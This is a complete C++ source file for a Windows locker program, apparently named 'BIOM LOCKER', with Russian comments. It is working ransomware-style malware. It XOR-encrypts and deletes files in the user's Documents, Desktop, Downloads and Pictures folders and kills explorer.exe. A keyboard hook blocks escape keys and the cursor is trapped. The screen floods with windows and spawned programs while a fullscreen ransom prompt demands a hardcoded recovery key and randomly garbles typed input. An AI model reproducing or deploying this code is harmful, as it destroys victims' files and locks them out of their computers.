#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <shlobj.h>
#include <string>
#include <vector>
#include <fstream>
#include <filesystem>
#include <thread>
#include <chrono>
#include <tlhelp32.h>
#include <random>
#include <mmsystem.h>

#pragma comment(lib, "winmm.lib")

namespace fs = std::filesystem;

static const wchar_t* MAIN_WINDOW_CLASS = L"BiomLockerMain";
static const wchar_t* SPAM_WINDOW_CLASS = L"BiomLockerSpam";

static const char* MASTER_PASSWORD = "0967";

static int g_stage = 0; 
static int g_timer_ticks = 0;
static std::string g_input;
static bool g_unlocked = false;
static HWND g_hwnd = nullptr;
static HHOOK g_kbHook = nullptr;
static bool g_running = true;

// --- МУЗЫКА ---
void PlayQuietMusic() {
    wchar_t exePath[MAX_PATH];
    GetModuleFileNameW(nullptr, exePath, MAX_PATH);
    fs::path dir = fs::path(exePath).parent_path();
    fs::path musicPath = dir / L"music.wav";
    if (!fs::exists(musicPath)) musicPath = dir / L"music.mp3";

    if (fs::exists(musicPath)) {
        std::wstring cmd = L"open \"" + musicPath.wstring() + L"\" type mpegvideo alias bgm";
        mciSendStringW(cmd.c_str(), nullptr, 0, nullptr);
        mciSendStringW(L"setaudio bgm volume to 200", nullptr, 0, nullptr);
        mciSendStringW(L"play bgm repeat", nullptr, 0, nullptr);
    }
}

void StopMusic() {
    mciSendStringW(L"close bgm", nullptr, 0, nullptr);
}

// --- ШИФРОВАНИЕ ---
static void EncryptFile(const fs::path& p) {
    std::error_code ec;
    if (!fs::is_regular_file(p, ec)) return;
    auto ext = p.extension().wstring();
    if (ext == L".locked" || ext == L".exe" || ext == L".dll" || ext == L".sys") return;
    auto sz = fs::file_size(p, ec);
    if (ec || sz == 0 || sz > 50 * 1024 * 1024) return;

    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();
    for (auto& c : data) c ^= 0x5A;
    std::ofstream out(p.wstring() + L".locked", std::ios::binary);
    out.write(data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}

static void EncryptDirectory(const fs::path& root) {
    std::error_code ec;
    for (auto& e : fs::recursive_directory_iterator(root, fs::directory_options::skip_permission_denied, ec)) {
        if (ec) continue;
        try { EncryptFile(e.path()); } catch (...) {}
    }
}

static void DecryptFile(const fs::path& p) {
    std::error_code ec;
    if (p.extension() != L".locked") return;
    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();
    for (auto& c : data) c ^= 0x5A;
    auto orig = p.wstring();
    orig = orig.substr(0, orig.size() - 7);
    std::ofstream out(orig, std::ios::binary);
    out.write(data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}

static void DecryptAllRoots() {
    wchar_t profile[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
        for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
            fs::path p = std::wstring(profile) + sub;
            std::error_code ec;
            if (!fs::exists(p, ec)) continue;
            for (auto& e : fs::recursive_directory_iterator(p, fs::directory_options::skip_permission_denied, ec)) {
                if (ec) continue;
                if (e.path().extension() == L".locked") {
                    try { DecryptFile(e.path()); } catch (...) {}
                }
            }
        }
    }
}

static bool CheckPassword(const std::string& input) {
    return input == MASTER_PASSWORD;
}

// --- ХУК КЛАВИАТУРЫ (БЕЗ БЛОКИРОВКИ ВВОДА) ---
// Мы не блокируем символы здесь, чтобы они доходили до WM_CHAR,
// но блокируем системные клавиши (Win, Esc и т.д.)
static LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && !g_unlocked) {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            if (k->vkCode == VK_LWIN || k->vkCode == VK_RWIN || k->vkCode == VK_ESCAPE || k->vkCode == VK_F4) return 1;
            if (k->vkCode == VK_TAB && (GetAsyncKeyState(VK_MENU) & 0x8000)) return 1;
        }
    }
    return CallNextHookEx(nullptr, nCode, wParam, lParam);
}

// --- УБИЙСТВО EXPLORER ---
static void KillExplorer() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe; pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"explorer.exe") == 0) {
                HANDLE p = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (p) { TerminateProcess(p, 0); CloseHandle(p); }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}

// --- ХАОС ПРОГРАММ ---
void LaunchChaos() {
    std::thread([]{
        WinExec("notepad.exe", SW_SHOW);
        Sleep(100);
        WinExec("calc.exe", SW_SHOW);
        Sleep(100);
        WinExec("cmd.exe", SW_SHOW);
        Sleep(100);
        WinExec("mspaint.exe", SW_SHOW);
    }).detach();
}

// --- ЛЕТАЮЩИЕ ОКНА ---
static LRESULT CALLBACK SpamWndProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps;
        HDC dc = BeginPaint(h, &ps);
        RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(20, 0, 0));
        FillRect(dc, &r, bg);
        DeleteObject(bg);
        SetTextColor(dc, RGB(255, 0, 0));
        SetBkMode(dc, TRANSPARENT);
        HFONT f = CreateFontW(16, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
        HFONT old = (HFONT)SelectObject(dc, f);
        DrawTextW(dc, L"BIOM HACK", -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
        SelectObject(dc, old); DeleteObject(f);
        EndPaint(h, &ps);
        return 0;
    }
    return DefWindowProcW(h, m, w, l);
}

void SpawnStorm() {
    WNDCLASSW wc = {};
    wc.lpfnWndProc = SpamWndProc;
    wc.hInstance = GetModuleHandle(nullptr);
    wc.hCursor = LoadCursor(nullptr, IDC_ARROW);
    wc.lpszClassName = SPAM_WINDOW_CLASS;
    RegisterClassW(&wc);

    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> disX(0, GetSystemMetrics(SM_CXSCREEN) - 150);
    std::uniform_int_distribution<> disY(0, GetSystemMetrics(SM_CYSCREEN) - 100);

    for (int i = 0; i < 100; i++) {
        CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, SPAM_WINDOW_CLASS, L"Error", WS_POPUP | WS_VISIBLE, disX(gen), disY(gen), 150, 80, nullptr, nullptr, GetModuleHandle(nullptr), nullptr);
    }

    std::thread([]{
        std::mt19937 gen(std::random_device{}());
        std::uniform_int_distribution<> dx(-15, 15);
        std::uniform_int_distribution<> dy(-15, 15);
        while (g_running && g_stage == 1) {
            HWND hSpam = FindWindowExW(nullptr, nullptr, SPAM_WINDOW_CLASS, nullptr);
            while (hSpam) {
                RECT r; GetWindowRect(hSpam, &r);
                SetWindowPos(hSpam, HWND_TOPMOST, r.left + dx(gen), r.top + dy(gen), 150, 80, SWP_NOACTIVATE);
                hSpam = FindWindowExW(nullptr, hSpam, SPAM_WINDOW_CLASS, nullptr);
            }
            Sleep(10);
        }
    }).detach();
}

// --- ГЛАВНОЕ ОКНО ---
static LRESULT CALLBACK WndProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    switch (m) {
    case WM_CREATE: 
        ShowCursor(FALSE); 
        return 0;
    case WM_CHAR: {
        if (g_unlocked || g_stage != 3) return 0;
        
        wchar_t ch = (wchar_t)w;
        
        // ЭФФЕКТ ЛАГОВ И СБОЕВ ПРИ ВВОДЕ
        // 30% шанс, что символ не запишется (как будто проглатывается)
        if (rand() % 100 < 30) {
            MessageBeep(MB_ICONERROR); // Звук ошибки
            InvalidateRect(h, nullptr, TRUE);
            return 0; 
        }
        
        // 10% шанс, что символ запишется дважды
        if (rand() % 100 < 10) {
            if (ch >= 32 && ch < 127 && g_input.size() < 64) {
                g_input.push_back((char)ch);
            }
        }

        if (ch == VK_BACK) { if (!g_input.empty()) g_input.pop_back(); }
        else if (ch == VK_RETURN) {
            if (CheckPassword(g_input)) {
                g_unlocked = true;
                g_running = false;
                StopMusic();
                DecryptAllRoots();
                
                HWND hSpam = FindWindowExW(nullptr, nullptr, SPAM_WINDOW_CLASS, nullptr);
                while (hSpam) { HWND next = FindWindowExW(nullptr, hSpam, SPAM_WINDOW_CLASS, nullptr); DestroyWindow(hSpam); hSpam = next; }
                InvalidateRect(h, nullptr, TRUE);
            } else {
                g_input.clear();
                MessageBeep(MB_ICONERROR);
            }
        } else if (ch >= 32 && ch < 127 && g_input.size() < 64) {
            g_input.push_back((char)ch);
        }
        
        InvalidateRect(h, nullptr, TRUE);
        return 0;
    }
    case WM_TIMER: {
        g_timer_ticks++;
        
        if (g_stage == 0 && g_timer_ticks > 30) { 
            g_stage = 1; 
            LaunchChaos(); 
            SpawnStorm();
        } else if (g_stage == 1 && g_timer_ticks > 60) { 
            g_stage = 2;
            g_timer_ticks = 0;
        } else if (g_stage == 2 && g_timer_ticks > 20) { 
            g_stage = 3;
            g_timer_ticks = 0;
            
            // Запускаем фоновый спавн окон на этапе ввода пароля
            std::thread([]{
                while (g_running && !g_unlocked) {
                    Sleep(2000);
                    if (g_stage == 3 && !g_unlocked) {
                        // Каждые 2 секунды открываем блокнот для отвлечения
                        WinExec("notepad.exe", SW_SHOW);
                    }
                }
            }).detach();
        }

        InvalidateRect(h, nullptr, FALSE);
        return 0;
    }
    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC dc = BeginPaint(h, &ps);
        RECT r; GetClientRect(h, &r);
        
        HBRUSH bg;
        if (g_stage == 0 || g_stage == 2) bg = CreateSolidBrush(RGB(0, 0, 0));
        else if (g_stage == 1) bg = CreateSolidBrush(RGB(10, 0, 0));
        else bg = CreateSolidBrush(RGB(15, 0, 0));
        
        FillRect(dc, &r, bg);
        DeleteObject(bg);
        SetBkMode(dc, TRANSPARENT);

        if (g_stage == 0) {
            SetTextColor(dc, RGB(0, 255, 0));
            HFONT f = CreateFontW(40, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
            HFONT old = (HFONT)SelectObject(dc, f);
            DrawTextW(dc, L"hello my biom haha hack divace", -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            SelectObject(dc, old); DeleteObject(f);
            
        } else if (g_stage == 2) {
            SetTextColor(dc, RGB(255, 255, 255));
            HFONT f = CreateFontW(24, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
            HFONT old = (HFONT)SelectObject(dc, f);
            RECT r2 = r; r2.left = 50; r2.top = 50;
            DrawTextW(dc, L"BIOS v4.0.1 - Initializing...", -1, &r2, DT_LEFT | DT_SINGLELINE);
            r2.top += 40;
            DrawTextW(dc, L"Loading System Services...", -1, &r2, DT_LEFT | DT_SINGLELINE);
            r2.top += 40;
            DrawTextW(dc, L"Checking disk C: ... ERROR", -1, &r2, DT_LEFT | DT_SINGLELINE);
            r2.top += 40;
            DrawTextW(dc, L"WARNING: Unauthorized access detected.", -1, &r2, DT_LEFT | DT_SINGLELINE);
            SelectObject(dc, old); DeleteObject(f);
            
        } else if (g_stage == 3) {
            SetTextColor(dc, RGB(255, 0, 0));
            HFONT f1 = CreateFontW(60, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
            HFONT old = (HFONT)SelectObject(dc, f1);
            RECT rt = r; rt.top += 50;
            DrawTextW(dc, L"BIOM LOCKER WIN", -1, &rt, DT_CENTER | DT_SINGLELINE | DT_TOP);
            SelectObject(dc, old); DeleteObject(f1);

            if (!g_unlocked) {
                SetTextColor(dc, RGB(200, 200, 200));
                HFONT f2 = CreateFontW(24, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
                SelectObject(dc, f2);
                RECT r2 = r; r2.top = r.bottom / 2;
                DrawTextW(dc, L"ALL YOUR FILES ARE ENCRYPTED", -1, &r2, DT_CENTER | DT_SINGLELINE);
                r2.top += 40;
                DrawTextW(dc, L"Enter recovery key (system unstable):", -1, &r2, DT_CENTER | DT_SINGLELINE);
                
                r2.top += 30;
                r2.left = r.right / 2 - 150; r2.right = r.right / 2 + 150; r2.bottom = r2.top + 40;
                HBRUSH box = CreateSolidBrush(RGB(0, 0, 0));
                HPEN pen = CreatePen(PS_SOLID, 2, RGB(255, 0, 0));
                HBRUSH oldb = (HBRUSH)SelectObject(dc, box);
                HPEN oldp = (HPEN)SelectObject(dc, pen);
                Rectangle(dc, r2.left, r2.top, r2.right, r2.bottom);
                SelectObject(dc, oldb); SelectObject(dc, oldp);
                DeleteObject(box); DeleteObject(pen);
                SetTextColor(dc, RGB(255, 255, 255));
                
                // Отрисовка введенного текста
                std::wstring masked(g_input.size(), L'*');
                RECT rt2 = r2;
                DrawTextW(dc, masked.c_str(), -1, &rt2, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                SelectObject(dc, old); DeleteObject(f2);
            } else {
                SetTextColor(dc, RGB(0, 255, 0));
                HFONT f3 = CreateFontW(48, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
                SelectObject(dc, f3);
                RECT r3 = r; r3.top = r.bottom / 2;
                DrawTextW(dc, L"RECOVERY SUCCESSFUL", -1, &r3, DT_CENTER | DT_SINGLELINE);
                SelectObject(dc, old); DeleteObject(f3);
                std::thread([]{
                    std::this_thread::sleep_for(std::chrono::seconds(2));
                    PostMessageW(g_hwnd, WM_CLOSE, 0, 0);
                }).detach();
            }
        }
        EndPaint(h, &ps);
        return 0;
    }
    case WM_CLOSE:
        if (g_unlocked) { ShowCursor(TRUE); DestroyWindow(h); }
        return 0;
    case WM_DESTROY: PostQuitMessage(0); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}

int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, LPWSTR, int) {
    CreateMutexW(nullptr, TRUE, L"BiomLockerMutex");
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;

    srand((unsigned int)time(NULL)); // Инициализация рандома для лагов

    PlayQuietMusic();
    g_kbHook = SetWindowsHookExW(WH_KEYBOARD_LL, KeyboardProc, GetModuleHandle(nullptr), 0);
    KillExplorer();

    std::thread([]{
        wchar_t profile[MAX_PATH];
        if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
            for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
                fs::path p = std::wstring(profile) + sub;
                std::error_code ec;
                if (fs::exists(p, ec)) EncryptDirectory(p);
            }
        }
    }).detach();

    WNDCLASSW wc = {};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInst;
    wc.hCursor = nullptr;
    wc.lpszClassName = MAIN_WINDOW_CLASS;
    RegisterClassW(&wc);

    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);

    g_hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, MAIN_WINDOW_CLASS, L"BIOM LOCKER", WS_POPUP | WS_VISIBLE, 0, 0, sw, sh, nullptr, nullptr, hInst, nullptr);
    SetWindowPos(g_hwnd, HWND_TOPMOST, 0, 0, sw, sh, SWP_SHOWWINDOW);

    RECT clip = {0, 0, sw, sh};
    ClipCursor(&clip);

    SetTimer(g_hwnd, 1, 100, nullptr);

    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    if (g_kbHook) UnhookWindowsHookEx(g_kbHook);
    ClipCursor(nullptr);
    ShowCursor(TRUE);
    WinExec("explorer.exe", SW_SHOW);
    return 0;
}
